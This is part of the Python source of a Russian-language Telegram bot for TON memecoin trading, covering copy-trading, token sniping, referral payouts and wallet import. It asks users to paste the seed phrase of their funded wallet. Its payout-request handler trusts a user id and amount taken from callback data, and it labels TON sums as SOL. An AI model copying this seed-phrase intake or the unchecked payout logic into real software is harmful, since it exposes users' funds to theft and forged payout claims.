    n = len(rows)
    wins = [r for r in rows if (r["pnl_lamports"] or 0) > 0]
    best = max([(r["pnl_lamports"] or 0) for r in rows], default=0)
    vol = sum((r["spent_lamports"] or 0) for r in rows)
    wr = (len(wins) / n * 100) if n else 0
    await render(bot, chat_id, uid, f"{em('pos','📊')} <b>Моя статистика</b>\n{DIV}\n"
                 f"сделок: <b>{n}</b> · прибыльных: <b>{len(wins)}</b>\n"
                 f"винрейт: <b>{wr:.0f}%</b>\nлучшая: <b>{sol_str(best / LAMPORTS)} {unit_of(chain_of(uid))}</b>\n"
                 f"оборот: <b>{sol_str(vol / LAMPORTS)} {unit_of(chain_of(uid))}</b>", kb_back())

@dp.callback_query(F.data == "m:prof")
async def cb_prof(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_profile(cb.bot, cb.from_user.id, cb.message.chat.id)

async def screen_history(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return c.execute(
                "SELECT action, detail, created_at FROM audit_log WHERE client_id = ? "
                "ORDER BY id DESC LIMIT 15", (cl["id"],)).fetchall()
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = [f"{em('hist','📜')} <b>История</b>", DIV]
    if not rows:
        lines.append("<i>пока пусто — здесь появятся сделки и выводы</i>")
    for r in rows:
        lines.append(f"<i>{r['created_at'][5:16]}</i> · {r['action']}\n<code>{(r['detail'] or '')[:44]}</code>")
    kb = [[Btn("Экспорт CSV", "hist:csv", "hist", "primary")]] + back_btn(uid) + \
         [[Btn("Меню", "m:main", "home")]]
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=kb))

async def screen_copy(bot: Bot, uid: int, chat_id: int, note: str = ""):
    if not await has_wallet(uid):
        STATE_DATA.setdefault(uid, {})["pending"] = "copy"
        await screen_need_wallet(bot, uid, chat_id, "copy")
        return
    cfgc = copy_cfg(uid)
    items = cfgc["items"]
    act = sum(1 for x in items if x["on"])
    text = (f"{em('star','⭐️')} <b>Копитрейдинг</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<i>Бот повторяет покупки кошельков-источников своим размером.</i>\n"
            f"{DIV}\n")
    if items:
        for i, it in enumerate(items, 1):
            text += f"{i}. {'🟢' if it['on'] else '⚪️'} <code>{short(it['t'], 6)}</code>\n"
        text += f"{DIV}\nисточников: <b>{act}</b> из {len(items)}\n"
    else:
        text += "источники: <i>не заданы</i>\n"
    _sz = (f"{sol_str(cfgc['amount'] / LAMPORTS)} {unit_of(chain_of(uid))}"
           if cfgc["mode"] == "fix" else f"{cfgc['pct']}% от свободного баланса")
    text += (f"размер копии: <b>{_sz}</b>\n"
             f"статус: <b>{'включено' if act else 'выключено'}</b>")
    rows = [[Btn("Добавить кошелёк", "copy:set", "wal", "success")]]
    for i, it in enumerate(items):
        rows.append([Btn(("🟢 " if it["on"] else "⚪️ ") + short(it["t"], 5),
                         f"copy:t:{i}", "check" if it["on"] else "cross",
                         "success" if it["on"] else "primary"),
                     Btn("✕", f"copy:d:{i}", "cross", "danger")])
    rows.append([Btn("TON", "copy:m:fix", "coin",
                     "success" if cfgc["mode"] == "fix" else "primary"),
                 Btn("% баланса", "copy:m:pct", "coin",
                     "success" if cfgc["mode"] == "pct" else "primary")])
    if cfgc["mode"] == "fix":
        rows.append([Btn("0.005", "copy:a:5000000", "coin"),
                     Btn("0.01", "copy:a:10000000", "coin"),
                     Btn("0.02", "copy:a:20000000", "coin")])
    else:
        rows.append([Btn(f"{p}%", f"copy:p:{p}", "coin") for p in (2, 5, 10)])
    rows.append([Btn("Своя сумма" if cfgc["mode"] == "fix" else "Свой %",
                     "copy:p:custom", "set", "primary")])
    if act:
        rows.append([Btn("Выключить всё", "copy:off", "cross", "danger")])
    rows.append([Btn("Меню", "m:main", "home", "primary")])
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=rows))

async def screen_snipe(bot: Bot, uid: int, chat_id: int, note: str = ""):
    if not await has_wallet(uid):
        STATE_DATA.setdefault(uid, {})["pending"] = "snipe"
        await screen_need_wallet(bot, uid, chat_id, "снайп")
        return
    c = snipe_cfg(uid)
    deps = snipe_deps(uid)
    _don = [d for d in deps if d["on"]]
    _sz = (f"{c['pct']}% от баланса" if c["mode"] == "pct"
           else f"{sol_str(c['amount'] / LAMPORTS)} {unit_of(chain_of(uid))}")
    text = (f"{em('rocket','🚀')} <b>Снайпы</b>\n{DIV}\n"
            f"{DIV}\n"
            f"{em('warn','⚠️')} <b>РИСКОВАНО</b>\n"
            "<i>Депозит можно слить за минуты. Если нет конкретной цели — не используйте.</i>\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<i>Бот сам покупает свежие минты, пока ты не у экрана. Два режима: по всем "
            "новым пулам с фильтром глубины и по деплойерам — только минты выбранных "
            "кошельков.</i>\n"
            f"{DIV}\n"
            "<b>Что проверяется перед входом</b>\n"
            "<i>возраст минта до 6 часов · глубина пула не ниже порога · вердикт по "
            "токену (honeypot, права, налоги) · нет уже открытой позиции по этому минту · "
            "лимит одновременных позиций</i>\n"
            f"{DIV}\n"
            "<b>Что не проверяется</b>\n"
            "<i>соцсети, держатели, история деплойера. Всё считается по публичным данным, "
            "быстрый вход не отменяет риска.</i>\n"
            f"{DIV}\n{em('bolt','⚡️')} <b>Комиссии кривой — не наши</b>\n"
            "<i>Токены с налогом на выход отсекаются фильтром — берём только контракты без побора.</i>\n"
            "<i>Газ платит сеть, не мы: 0.05 TON за покупку и 0.06 TON за продажу. Большая часть возвращается сдачей, реально списываются копейки.</i>\n"
            "<i>Вход 0.005 TON невыгоден — комиссия съест почти всё. Нормально от 0.5 TON и выше.</i>\n"
            + ("<i>0.005 бери только на самом старте, пока токен растёт.</i>\n"
               if c["mode"] == "fix" and c["amount"] < 50_000_000 else "")
            + f"{DIV}\nстатус: <b>{'включено' if c['on'] else 'выключено'}</b>\n"
            f"фильтр ликвидности: <b>≥ ${c['min_liq']}</b>\n"
            f"налог на выход: <b>{'без налога' if c['max_tax'] == 0 else ('любой' if c['max_tax'] < 0 else '≤ ' + str(c['max_tax'] // 100) + '%')}</b>\n"
            f"сумма входа: <b>{_sz}</b>\n"
            f"деплойеры: <b>{len(_don)} из {len(deps)}</b>")
    rows = [[Btn("Выключить" if c["on"] else "Включить",
                 "snipe:off" if c["on"] else "snipe:on",
                 "cross" if c["on"] else "check", "danger" if c["on"] else "success")],
            [Btn("≥ $300", "snipe:liq:300", "coin"),
             Btn("≥ $1K", "snipe:liq:1000", "coin"),
             Btn("≥ $3K", "snipe:liq:3000", "coin")],
            [Btn("налог ≤ 1%", "snipe:tax:100", "bolt", "success" if c["max_tax"] == 100 else "primary"),
             Btn("≤ 5%", "snipe:tax:500", "bolt", "success" if c["max_tax"] == 500 else "primary"),
             Btn("любой", "snipe:tax:-1", "bolt", "success" if c["max_tax"] < 0 else "primary")],
            [Btn("TON", "snipe:m:fix", "coin",
                 "success" if c["mode"] == "fix" else "primary"),
             Btn("% баланса", "snipe:m:pct", "coin",
                 "success" if c["mode"] == "pct" else "primary")]]
    if c["mode"] == "pct":
        rows.append([Btn(f"{p}%", f"snipe:pct:{p}", "coin") for p in (2, 5, 10)])
    else:
        rows.append([Btn("0.005", "snipe:amt:5000000", "coin"),
                     Btn("0.01", "snipe:amt:10000000", "coin"),
                     Btn("0.05", "snipe:amt:50000000", "coin")])
    rows.append([Btn("Свой %" if c["mode"] == "pct" else "Своя сумма",
                     "snipe:x", "set", "primary")])
    for _i, _d in enumerate(deps):
        rows.append([Btn(("● " if _d["on"] else "○ ") + short(_d["a"], 8),
                         f"snipe:d:t:{_i}", "check" if _d["on"] else "cross",
                         "success" if _d["on"] else "primary"),
                     Btn("✕", f"snipe:d:x:{_i}", "cross", "danger")])
    rows.append([Btn("Добавить деплойера", "snipe:d:add", "plus", "primary")])
    rows.append([Btn("Меню", "m:main", "home", "primary")])
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data == "snipe:d:add")
async def cb_dep_add(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await state.set_state(S.snipe_dep)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('star','⭐️')} <b>Деплойер</b>\n{DIV}\n"
                 "<i>Пришли адрес кошелька, который деплоит монеты. Как только он выпустит "
                 "жетон, бот купит его в первую очередь.</i>", kb_back())


@dp.message(S.snipe_dep, ~F.text.startswith("/"))
async def st_dep(m: Message, state: FSMContext):
    uid = m.from_user.id
    _sp = (m.text or "").strip().split()
    a = ""
    if _sp:
        try:
            a = ton.addr_friendly(_sp[0])
        except Exception:
            a = ""
    if not a:
        await m.answer("не похоже на адрес TON — пришли EQ… или UQ…")
        return
    await state.clear()
    data = _load_json(DEP_PATH)
    lst = [x for x in (data.get(str(uid)) or []) if isinstance(x, dict)]
    if any((x.get("a") or "") == a for x in lst):
        await screen_snipe(m.bot, uid, m.chat.id, "такой деплойер уже добавлен")
        return
    lst.append({"a": a, "on": 1})
    data[str(uid)] = lst
    _save_json(DEP_PATH, data)
    await screen_snipe(m.bot, uid, m.chat.id, f"добавлен <code>{a}</code>")


@dp.callback_query(F.data.startswith("snipe:d:t:"))
async def cb_dep_tog(cb: CallbackQuery):
    uid = cb.from_user.id
    try:
        _i = int(cb.data.split(":")[3])
    except (IndexError, ValueError):
        await cb.answer("кнопка устарела")
        return
    note = "список обновился"
    data = _load_json(DEP_PATH)
    lst = [x for x in (data.get(str(uid)) or [])
           if isinstance(x, dict) and (x.get("a") or "").strip()]
    if 0 <= _i < len(lst):
        lst[_i]["on"] = 0 if lst[_i].get("on", 1) else 1
        note = "включён" if lst[_i]["on"] else "выключен"
        data[str(uid)] = lst
        try:
            _save_json(DEP_PATH, data)
        except Exception as e:
            note = "не сохранилось: %s" % str(e)[:40]
    await cb.answer(note)
    await screen_snipe(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.startswith("snipe:d:x:"))
async def cb_dep_del(cb: CallbackQuery):
    uid = cb.from_user.id
    try:
        _i = int(cb.data.split(":")[3])
    except (IndexError, ValueError):
        await cb.answer("кнопка устарела")
        return
    note = "список обновился"
    data = _load_json(DEP_PATH)
    lst = [x for x in (data.get(str(uid)) or [])
           if isinstance(x, dict) and (x.get("a") or "").strip()]
    if 0 <= _i < len(lst):
        _a = lst.pop(_i)
        note = "удалён %s" % short(_a.get("a") or "", 6)
        data[str(uid)] = lst
        try:
            _save_json(DEP_PATH, data)
        except Exception as e:
            note = "не сохранилось: %s" % str(e)[:40]
    await cb.answer(note)
    await screen_snipe(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.in_({"snipe:m:fix", "snipe:m:pct"}))
async def cb_snipe_mode(cb: CallbackQuery):
    uid = cb.from_user.id
    data = _load_json(SNIPE_PATH)
    data[str(uid)] = {**snipe_cfg(uid),
                      "mode": "fix" if cb.data.endswith("fix") else "pct"}
    _save_json(SNIPE_PATH, data)
    await cb.answer("режим суммы")
    await screen_snipe(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.startswith("snipe:pct:"))
async def cb_snipe_pct(cb: CallbackQuery):
    uid = cb.from_user.id
    v = int(cb.data.split(":")[2])
    data = _load_json(SNIPE_PATH)
    data[str(uid)] = {**snipe_cfg(uid), "mode": "pct", "pct": v}
    _save_json(SNIPE_PATH, data)
    await cb.answer(f"{v}%")
    await screen_snipe(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data == "snipe:x")
async def cb_snipe_custom(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    _pc = snipe_cfg(cb.from_user.id)["mode"] == "pct"
    await state.set_state(S.snipe_amt)
    _h = ("Сколько процентов от свободного баланса тратить на один снайп? От 1 до 100."
          if _pc else "Сколько TON тратить на один снайп? От 0.005 до 10.")
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('set','⚙️')} <b>{'Свой процент' if _pc else 'Своя сумма входа'}</b>\n{DIV}\n"
                 f"{_h}\n<i>Держи в рамках лимита на сделку.</i>", kb_cancel())


@dp.message(S.snipe_amt, ~F.text.startswith("/"))
async def st_snipe_amt(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass
    _pc = snipe_cfg(uid)["mode"] == "pct"
    raw = (m.text or "").replace("%", "").replace(",", ".").strip()
    try:
        val = float(raw)
    except ValueError:
        await render(m.bot, chat_id, uid,
                     f"{em('cross','❌')} Нужно число, например <code>{'25' if _pc else '0.015'}</code>.",
                     kb_cancel())
        return
    if _pc:
        if not 1 <= val <= 100:
            await render(m.bot, chat_id, uid,
                         f"{em('cross','❌')} Допустимо от 1 до 100 процентов.", kb_cancel())
            return
        _d = _load_json(SNIPE_PATH)
        _d[str(uid)] = {**snipe_cfg(uid), "pct": int(val), "mode": "pct"}
        _save_json(SNIPE_PATH, _d)
        await state.clear()
        await screen_snipe(m.bot, uid, chat_id, f"{em('check','✅')} процент входа: {int(val)}%")
        return
    if not 0.005 <= val <= 10:
        await render(m.bot, chat_id, uid,
                     f"{em('cross','❌')} Допустимо от 0.005 до 10 TON.", kb_cancel())
        return
    data = _load_json(SNIPE_PATH)
    data[str(uid)] = {**snipe_cfg(uid), "amount": int(val * LAMPORTS), "mode": "fix"}
    _save_json(SNIPE_PATH, data)
    await state.clear()
    await screen_snipe(m.bot, uid, chat_id, f"{em('check','✅')} сумма: {sol_str(val)} TON")


async def screen_referral(bot: Bot, uid: int, chat_id: int, note: str = ""):
    def work():
        c = _conn()
        try:
            n = c.execute("SELECT COUNT(*) n FROM clients WHERE referred_by = ?", (uid,)).fetchone()["n"]
            me = c.execute("""SELECT COALESCE(ref_earned, 0) e, COALESCE(ref_paid, 0) p\n                              FROM clients WHERE telegram_id = ?""", (uid,)).fetchone()
            return n, (me["e"] if me else 0), (me["p"] if me else 0)
        finally:
            c.close()
    n, earned, paid = await asyncio.to_thread(work)
    due = max(0, earned - paid)
    sol_p, ton_p = await asyncio.to_thread(_fx)

    def both(v: int) -> str:
        base = v / LAMPORTS
        if ton_p:
            return "%s TON · ≈$%.2f" % (sol_str(base), base * ton_p)
        return "%s TON" % sol_str(base)
    link = f"https://t.me/{BOT_USER}?start=ref_{uid}"
    text = (f"{em('star','⭐️')} <b>Рефералка</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + f"<i>С каждого процента комиссии приглашённого тебе идёт {REF_PCT:g}%. "
            "Начисление идёт с продаж, покупки бесплатны.</i>\n"
            f"{DIV}\n"
            f"приглашено: <b>{n}</b>\n"
            f"начислено: <b>{both(earned)}</b>\n"
            f"выплачено: <b>{both(paid)}</b>\n"
            f"к выплате: <b>{both(due)}</b>\n\n"
            f"<code>{link}</code>")
    rows = [[Btn("Поделиться", url=f"https://t.me/share/url?url={link}")],
            [Btn("💎 Запросить выплату", "ref:pay", None, "success")],
            [Btn("Меню", "m:main", "home", "primary")]]
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("ref:pay"))
async def cb_ref_pay(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    parts = cb.data.split(":")
    cur = parts[2] if len(parts) > 2 else ""

    def work():
        c = _conn()
        try:
            me = c.execute("""SELECT COALESCE(ref_earned, 0) e, COALESCE(ref_paid, 0) p\n                              FROM clients WHERE telegram_id = ?""", (uid,)).fetchone()
            return max(0, (me["e"] if me else 0) - (me["p"] if me else 0))
        finally:
            c.close()
    due = await asyncio.to_thread(work)
    if due < 1000:
        await cb.answer()
        await render(cb.bot, cb.message.chat.id, uid,
                     f"{em('diamond','💎')} <b>Выплата</b>\n{DIV}\n"
                     "<b>Пока нечего выводить</b>\n\n"
                     "<i>начисления идут с комиссии приглашённых — позови кого-нибудь "
                     "по своей ссылке, и процент начнёт капать</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Меню", "m:main", "home", "primary")]]))
        return
    sol_p, ton_p = await asyncio.to_thread(_fx)

    def both(v: int) -> str:
        base = v / LAMPORTS
        if ton_p:
            return "%s TON · ≈$%.2f" % (sol_str(base), base * ton_p)
        return "%s TON" % sol_str(base)

    if not cur:
        cur = "TON"

    def _addr():
        c = _conn()
        try:
            r = c.execute("SELECT payout_address FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
            return (r["payout_address"] if r else "") or ""
        finally:
            c.close()

    addr = await asyncio.to_thread(_addr)
    if not addr:
        await cb.answer()
        STATE_DATA.setdefault(uid, {})["ref_net"] = cur
        await state.set_state(S.ref_addr)
        await render(cb.bot, cb.message.chat.id, uid,
                     f"{em('diamond','\U0001F48E')} <b>Куда выплатить?</b>\n{DIV}\n"
                     f"к выплате: <b>{both(due)}</b>\n\n"
                     "<i>пришли адрес кошелька TON — модератор отправит на него</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Меню", "m:main", "home", "primary")]]))
        return
    await cb.answer()
    await _ref_confirm(cb.bot, uid, cb.message.chat.id, cur, addr, due)


def _ref_sum(v: int, sol_p: float, ton_p: float) -> str:
    base = v / LAMPORTS
    if sol_p and ton_p:
        return "%s SOL · ≈%s TON" % (sol_str(base), sol_str(base * sol_p / ton_p))
    return "%s SOL" % sol_str(base)


async def _ref_confirm(bot: Bot, uid: int, chat_id: int, cur: str, addr: str, due: int):
    sol_p, ton_p = await asyncio.to_thread(_fx)
    txt = _ref_sum(due, sol_p, ton_p)
    await render(bot, chat_id, uid,
                 f"{em('diamond','\U0001F48E')} <b>Проверь заявку</b>\n{DIV}\n"
                 f"сеть: <b>{esc(cur)}</b>\nадрес: <code>{esc(addr)}</code>\n"
                 f"сумма: <b>{txt}</b>\n\n"
                 "<i>модератор отправит вручную, потом придёт уведомление</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Отправить заявку", f"refgo:{uid}:{due}", None, "success")],
                     [Btn("Изменить адрес", "refaddr", None, "primary")],
                     [Btn("Меню", "m:main", "home", "primary")]]))


@dp.callback_query(F.data == "refaddr")
async def cb_refaddr(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await state.set_state(S.ref_addr)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('diamond','\U0001F48E')} <b>Куда выплатить?</b>\n\n"
                 "<i>пришли адрес кошелька TON</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Меню", "m:main", "home", "primary")]]))


@dp.message(S.ref_addr, ~F.text.startswith("/"))
async def st_ref_addr(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    addr = (m.text or "").strip()
    if not TON_RE.fullmatch(addr):
        await render(m.bot, chat_id, uid,
                     f"{em('cross','❌')} <b>Не похоже на адрес TON</b>\n{DIV}\n"
                     "<i>нужен адрес на EQ… или UQ…, 48 символов</i>", kb_cancel())
        return

    def work():
        c = _conn()
        try:
            ensure_client(c, uid)
            c.execute("UPDATE clients SET payout_address = ? WHERE telegram_id = ?", (addr, uid))
            me = c.execute("""SELECT COALESCE(ref_earned, 0) e, COALESCE(ref_paid, 0) p
                              FROM clients WHERE telegram_id = ?""", (uid,)).fetchone()
            c.commit()
            return max(0, (me["e"] if me else 0) - (me["p"] if me else 0))
        finally:
            c.close()

    due = await asyncio.to_thread(work)
    await state.clear()
    if due < 1000:
        await screen_referral(m.bot, uid, chat_id, "пока нечего выводить")
        return
    await _ref_confirm(m.bot, uid, chat_id,
                       STATE_DATA.get(uid, {}).get("ref_net") or "TON", addr, due)


@dp.callback_query(F.data.startswith("refgo:"))
async def cb_ref_go(cb: CallbackQuery):
    _, uid_s, due_s = cb.data.split(":")
    uid, due = int(uid_s), int(due_s)

    def work():
        c = _conn()
        try:
            r = c.execute("SELECT payout_address FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
            return (r["payout_address"] if r else "") or ""
        finally:
            c.close()

    addr = await asyncio.to_thread(work)
    if not addr:
        await cb.answer("нет адреса", show_alert=True)
        return
    await cb.answer("заявка у модераторов")
    sol_p, ton_p = await asyncio.to_thread(_fx)
    txt = _ref_sum(due, sol_p, ton_p)
    uname = "@" + cb.from_user.username if cb.from_user.username else "—"
    body = (f"{em('diamond','\U0001F48E')} <b>Заявка на выплату</b>\n{DIV}\n"
            f"клиент: {esc(uname)} · <code>{uid}</code>\n"
            f"сеть: <b>TON</b>\nадрес: <code>{esc(addr)}</code>\n"
            f"сумма: <b>{txt}</b>\n\n"
            "<i>отправь вручную и нажми «Отправлено»</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Отправлено", f"refdone:{uid}:{due}", None, "success")],
        [Btn("Чат с клиентом", url=f"tg://user?id={uid}")]])
    for mid in MODERATORS:
        try:
            await cb.bot.send_message(mid, body, reply_markup=kb)
        except Exception:
            pass
    await _safe_send(cb.bot, uid,
                     f"{em('check','✅')} заявка на выплату у модераторов — жди перевод")
    await screen_referral(cb.bot, cb.from_user.id, cb.message.chat.id, "заявка отправлена модераторам")


@dp.callback_query(F.data.startswith("refdone:"))
async def cb_refdone(cb: CallbackQuery):
    _, uid_s, due_s = cb.data.split(":")
    uid, due = int(uid_s), int(due_s)
    if not is_admin(cb.from_user.id):
        await cb.answer("только для админов", show_alert=True)
        return

    def work():
        c = _conn()
        try:
            c.execute("UPDATE clients SET ref_paid = COALESCE(ref_paid, 0) + ? WHERE telegram_id = ?",
                      (due, uid))
            c.commit()
        finally:
            c.close()

    await asyncio.to_thread(work)
    await cb.answer("отмечено")
    try:
        await cb.message.edit_reply_markup(reply_markup=None)
        await cb.message.edit_text((cb.message.html_text or "") + "\n\n✅ <b>выплачено</b>")
    except Exception:
        pass
    sol_p, ton_p = await asyncio.to_thread(_fx)
    await _safe_send(cb.bot, uid,
                     f"{em('check','✅')} <b>Выплачено</b>\n{DIV}\n"
                     f"{_ref_sum(due, sol_p, ton_p)}\n\n<i>спасибо, что с нами</i>")


async def show_banner(bot: Bot, uid: int, chat_id: int):
    old = BANNER_MID.pop(uid, None)
    if old:
        try:
            await bot.delete_message(chat_id, old)
        except Exception:
            pass
    if not os.path.exists(BANNER):
        return
    try:
        msg = await bot.send_photo(chat_id, FSInputFile(BANNER),
                                   caption=f"{em('bolt','⚡️')} <b>PumpRadar</b> · терминал мемкоинов")
        BANNER_MID[uid] = msg.message_id
        MID.pop(uid, None)
    except Exception:
        pass


async def screen_lang(bot: Bot, uid: int, chat_id: int, note: str = ""):
    text = (f"{em('help','🌐')} <b>Язык / Language</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<i>Выбери язык бота · Choose your language · 选择语言 · Elige idioma · Dil seç</i>")
    rows, pair = [], []
    for code, label in i18n.LANGS:
        pair.append(Btn(label, f"lang:{code}", "star"))
        if len(pair) == 2:
            rows.append(pair)
            pair = []
    if pair:
        rows.append(pair)
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("lang:"))
async def cb_lang(cb: CallbackQuery):
    code = cb.data[5:]
    if code not in {c for c, _ in i18n.LANGS}:
        await cb.answer()
        return
    await asyncio.to_thread(set_lang, cb.from_user.id, code)
    CUR["v"] = code
    await cb.answer("ok")
    if await asyncio.to_thread(chain_picked, cb.from_user.id):
        await screen_main(cb.bot, cb.from_user.id, cb.message.chat.id)
    else:
        await screen_chain(cb.bot, cb.from_user.id, cb.message.chat.id)


async def screen_chain(bot: Bot, uid: int, chat_id: int, note: str = ""):
    text = (f"💎 <b>Сеть</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<b>TON</b> — работает, торговля открыта\n"
            "<i>Solana уже в разработке: подключим, как только будет готова. Пока весь терминал живёт в TON.</i>")
    rows = [[Btn("💎 TON", "chain:ton", None, "primary")],
            [Btn("Меню", "m:main", "home", "primary")]]
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("chain:"))
async def cb_chain(cb: CallbackQuery):
    code = cb.data[6:]
    if code not in CHAINS:
        await cb.answer()
        return
    await asyncio.to_thread(set_chain, cb.from_user.id, code)
    CHAINU[cb.from_user.id] = code
    await cb.answer("ok")
    await screen_main(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data == "m:chain")
async def cb_chain_menu(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_chain(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data == "m:lang")
async def cb_lang_menu(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_lang(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.message(CommandStart())
async def cmd_start(m: Message, state: FSMContext):
    await state.clear()
    STATE_DATA.pop(m.from_user.id, None)
    MID.pop(m.from_user.id, None)
    MTYPE.pop(m.from_user.id, None)
    ref = None
    parts = (m.text or "").split(maxsplit=1)
    if len(parts) > 1 and parts[1].startswith("ref_"):
        try:
            ref = int(parts[1][4:])
        except ValueError:
            ref = None
    try:
        await m.delete()
    except Exception:
        pass
    def reg():
        c = _conn()
        try:
            new = c.execute("SELECT id FROM clients WHERE telegram_id = ?", (m.from_user.id,)).fetchone() is None
            ensure_client(c, m.from_user.id, ref if ref and ref != m.from_user.id else None)
            return new
        finally:
            c.close()
    if await asyncio.to_thread(reg):
        uname = f"@{m.from_user.username}" if m.from_user.username else "—"
        who = esc((m.from_user.full_name or "")[:60])
        extra = f"\nпривёл: <code>{ref}</code>" if ref and ref != m.from_user.id else ""
        asyncio.create_task(notify_admins(m.bot,
            f"{em('bolt', '⚡️')} <b>Новый клиент</b>\n{DIV}\n"
            f"тг: <code>{m.from_user.id}</code>\n{uname}\n{who}{extra}"))
    def has_lang():
        c = _conn()
        try:
            r = c.execute("SELECT lang FROM clients WHERE telegram_id = ?", (m.from_user.id,)).fetchone()
            return bool(r and r["lang"])
        finally:
            c.close()
    if not await asyncio.to_thread(has_lang):
        await screen_lang(m.bot, m.from_user.id, m.chat.id)
    elif not await asyncio.to_thread(chain_picked, m.from_user.id):
        await screen_chain(m.bot, m.from_user.id, m.chat.id)
    else:
        await screen_main(m.bot, m.from_user.id, m.chat.id)

@dp.message(Command("menu"))
async def cmd_menu(m: Message, state: FSMContext):
    await state.clear()
    MID.pop(m.from_user.id, None)
    MTYPE.pop(m.from_user.id, None)
    try:
        await m.delete()
    except Exception:
        pass
    await screen_main(m.bot, m.from_user.id, m.chat.id)

@dp.message(Command("import", "add"))
async def cmd_import(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    await ask_phrase(m.bot, m.from_user.id, m.chat.id, state)

async def ask_phrase(bot: Bot, uid: int, chat_id: int, state: FSMContext):
    await state.set_state(S.imp)
    ton = await asyncio.to_thread(chain_of, uid) == "ton"
    body = ("Пришли сид-фразу TON одним сообщением.\n\n"
            "<i>12 или 24 слова из словаря TON через пробел. Сообщение сразу удалю, фразу зашифрую.</i>"
            if ton else
            "Пришли сид-фразу одним сообщением.\n\n"
            "<i>12 или 24 слова через пробел. Сообщение сразу удалю, фразу зашифрую.</i>")
    await render(bot, chat_id, uid,
                 f"{em('wal','👛')} <b>Подключение кошелька</b>\n{DIV}\n"
                 + body + "\n"
                 "<i>Кошелёк с деньгами — тот, что уже используешь. Переводить ничего не нужно.</i>",
                 kb_cancel())

    # ---------------------------------------------------------------- меню
@dp.callback_query(F.data == "m:main")
async def cb_main(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    STATE_DATA.pop(cb.from_user.id, None)
    await cb.answer()
    await screen_main(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:add")
async def cb_add(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await ask_phrase(cb.bot, cb.from_user.id, cb.message.chat.id, state)

@dp.callback_query(F.data == "m:term")
async def cb_term(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_terminal(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:wal")
async def cb_wal(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_wallets(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("w:"))
async def cb_wallet(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    wid = int(cb.data[2:])
    d = STATE_DATA.setdefault(cb.from_user.id, {})
    d["wid"] = wid
    try:
        def _s():
            c = _conn()
            try:
                ensure_client(c, cb.from_user.id)
                c.execute("UPDATE clients SET active_wallet = ? WHERE telegram_id = ?", (wid, cb.from_user.id))
                c.commit()
            finally:
                c.close()
        await asyncio.to_thread(_s)
    except Exception:
        pass
    if d.get("pending") == "buy" and d.get("mint"):
        d.pop("pending", None)
        await show_token_amount(cb.bot, cb.from_user.id, cb.message.chat.id, d["mint"], state)
        return
    await screen_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, wid)

@dp.callback_query(F.data.startswith("ph:"))
async def cb_phrase(cb: CallbackQuery):
    await cb.answer()
    await screen_phrase(cb.bot, cb.from_user.id, cb.message.chat.id, int(cb.data[3:]))

@dp.callback_query(F.data == "m:bal")
async def cb_bal(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    if not await has_wallet(cb.from_user.id):
        STATE_DATA.setdefault(cb.from_user.id, {})["pending"] = "balance"
        await screen_need_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, "balance")
        return
    await screen_balance(cb.bot, cb.from_user.id, cb.message.chat.id)

